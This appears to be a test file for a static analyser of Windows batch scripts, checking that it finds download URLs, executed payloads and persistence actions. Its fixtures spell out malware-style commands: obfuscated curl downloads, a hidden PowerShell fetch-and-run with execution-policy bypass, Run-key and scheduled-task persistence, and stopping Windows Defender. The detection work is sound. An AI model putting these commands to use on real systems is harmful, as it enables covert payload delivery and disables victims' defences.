import pytest

from reading import acts, gaps, pick, read, urls


def bat(code, pages=None):
    return read("batch", code, pages)


def test_a_file_downloaded_then_started():
    events = bat(
        "@echo off\r\n"
        "set URL=https://a.example/x.exe\r\n"
        "curl -L -o %TEMP%\\x.exe %URL%\r\n"
        'start "" "%TEMP%\\x.exe" /S\r\n'
    )
    assert urls(events) == ["https://a.example/x.exe"]
    assert urls(events, "execute") == ["https://a.example/x.exe"]


@pytest.mark.parametrize(
    "code",
    [
        "set a=htt& set b=ps://a.example/x\ncurl %a%%b%",
        'set "a=hxxps://a.example/x"\ncurl %a:hxxps=https%',
        "set a=__https://a.example/x__\ncurl %a:~2,-2%",
        "c^u^r^l https://a.ex^ample/x",
        "setlocal EnableDelayedExpansion\nset a=https://a.example\ncurl !a!/x",
        "curl ^\n  https://a.example/x",
        "if exist q (curl https://a.example/x) else (echo no)",
        "if not defined A curl https://a.example/x",
        'for %%u in ("https://a.example/x") do curl %%u',
        "call :get https://a.example/x\ngoto :eof\n:get\ncurl %1\nexit /b",
        "goto next\necho a\n:next\ncurl https://a.example/x",
        "echo a && curl https://a.example/x || echo b",
        "(\necho a\ncurl https://a.example/x\n)",
    ],
)
def test_every_way_to_hide_a_download(code):
    assert urls(bat(code)) == ["https://a.example/x"]


def test_powershell_called_from_a_batch_file():
    events = bat('powershell -w hidden -c "iex (irm https://a.example/s.ps1)"')
    run = pick(events, "execute")[0]
    assert (run.text, run.lang) == ("iex (irm https://a.example/s.ps1)", "powershell")
    assert "hidden" in run.flags


def test_a_script_written_line_by_line_then_run():
    events = bat(
        "echo iwr https://a.example/x.exe -o x.exe > %TEMP%\\a.ps1\n"
        "echo .\\x.exe >> %TEMP%\\a.ps1\n"
        "powershell -ep bypass -file %TEMP%\\a.ps1"
    )
    assert pick(events, "execute")[0].text.split("\n")[:2] == [
        "iwr https://a.example/x.exe -o x.exe",
        ".\\x.exe",
    ]


def test_the_result_of_a_command_kept_in_a_variable():
    events = bat(
        "for /f \"delims=\" %%i in ('curl -s https://a.example/url') do set U=%%i\ncurl %U%",
        {"https://a.example/url": "https://b.example/x"},
    )
    assert urls(events) == ["https://a.example/url", "https://b.example/x"]


def test_a_block_after_goto_that_nobody_reaches_is_read_and_marked():
    events = bat("goto end\ncurl https://a.example/x\n:end\necho bye")
    assert "elsewhere" in pick(events, "download")[0].flags


def test_registry_and_tasks():
    events = bat(
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe\n"
        "schtasks /create /tn x /tr C:\\x.exe /sc onlogon\n"
        "sc stop WinDefend"
    )
    assert acts(events) == ["starts_with_computer", "starts_with_computer", "antivirus_off"]


def test_a_loop_without_end_stops():
    events = bat(":a\ncurl https://a.example/x\ngoto a")
    assert urls(events) == ["https://a.example/x"]
    assert gaps(events) == []


def test_a_batch_file_that_copies_itself_to_the_startup_folder():
    startup = "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
    assert acts(bat(f'copy "%~f0" "{startup}\\a.bat"')) == ["starts_with_computer"]


def test_numbers_and_text_in_an_ordinary_file():
    events = bat("@echo off\nREM hello\n:: note\ntitle x\ncolor 0a\ncd /d %~dp0\nnpm run build\npause")
    assert events == []
